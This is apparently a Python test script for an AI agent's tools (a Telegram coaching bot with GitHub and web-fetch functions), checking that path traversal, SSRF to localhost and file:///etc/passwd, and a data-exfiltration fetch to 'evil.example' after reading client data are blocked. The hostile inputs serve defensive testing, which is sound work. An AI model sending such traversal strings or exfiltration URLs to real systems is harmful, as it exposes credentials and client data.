import asyncio, os, sys, datetime
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
os.environ.update(CLAUDE_CODE_OAUTH_TOKEN="x", TELEGRAM_BOT_TOKEN="1:x", ALLOWED_USER_IDS="42", SUPABASE_URL="http://127.0.0.1:8768", SUPABASE_SERVICE_KEY="k", GITHUB_TOKEN="g", NO_PROXY="127.0.0.1", no_proxy="127.0.0.1")
from agent import tools, storage, confirm, brief, config
from agent.tools import github
storage.init(); storage.backup(); print("backup:", os.listdir(config.DATA_DIR/"backups"))
sent=[]
async def snd(c,t): sent.append(t)
confirm.set_sender(snd)
calls=[]
async def fake_call(method, path, **kw):
    calls.append((method, path))
    if path.endswith("/issues"): return {"number":7,"html_url":"https://github.com/x/y/issues/7"}
    return {}
github._call = fake_call
async def go():
    ctx={"chat_id":42}
    r=lambda n,a,c=ctx: tools.run(n,a,c)
    print("1 traversal table:", (await r("coaching_query",{"table":"../auth/v1/admin/users"}))[0][:70])
    print("2 traversal repo :", (await r("github_read_file",{"repo":"../../user","path":"x"}))[0][:60])
    print("3 traversal path :", (await r("github_read_file",{"repo":"Ben-Fit","path":"../../../user/keys"}))[0][:60])
    print("4 ssrf localhost :", (await r("fetch_page",{"url":"http://127.0.0.1:8768/rest/v1/profiles"}, {"chat_id":1}))[0][:70])
    print("5 ssrf file      :", (await r("fetch_page",{"url":"file:///etc/passwd"}, {"chat_id":1}))[0][:70])
    await r("coaching_bilan",{"name":"athl"}); print("6 tainted:", ctx.get("tainted"))
    print("7 fetch après données clients:", (await r("fetch_page",{"url":"https://evil.example/?d=x"}))[0][:80])
    print("8 vocal après données clients:", (await r("send_voice_note",{"text":"x"}))[0][:50])
    out=(await r("github_create_issue",{"repo":"Ben-Fit","title":"Bug","body":"détail"}))[0]
    await asyncio.sleep(0.05)
    print("9 issue ->", out[:40], "| appels GitHub:", calls, "| message:", sent[-1][:60].replace("\n"," / "))
    print("10 /non:", confirm.cancel(42), "| /ok après annulation:", await confirm.execute(42), calls)
    await r("github_create_issue",{"repo":"Ben-Fit","title":"Bug","body":"d"}); print("11 /ok:", await confirm.execute(42), calls)
    # rattrapage
    config.BRIEF_TIME="00:01"; config.BRIEF_CATCHUP_UNTIL="23:59"; print("12 manqué:", brief.missed_today()); brief.mark_sent(); print("   après envoi:", brief.missed_today())
asyncio.run(go())
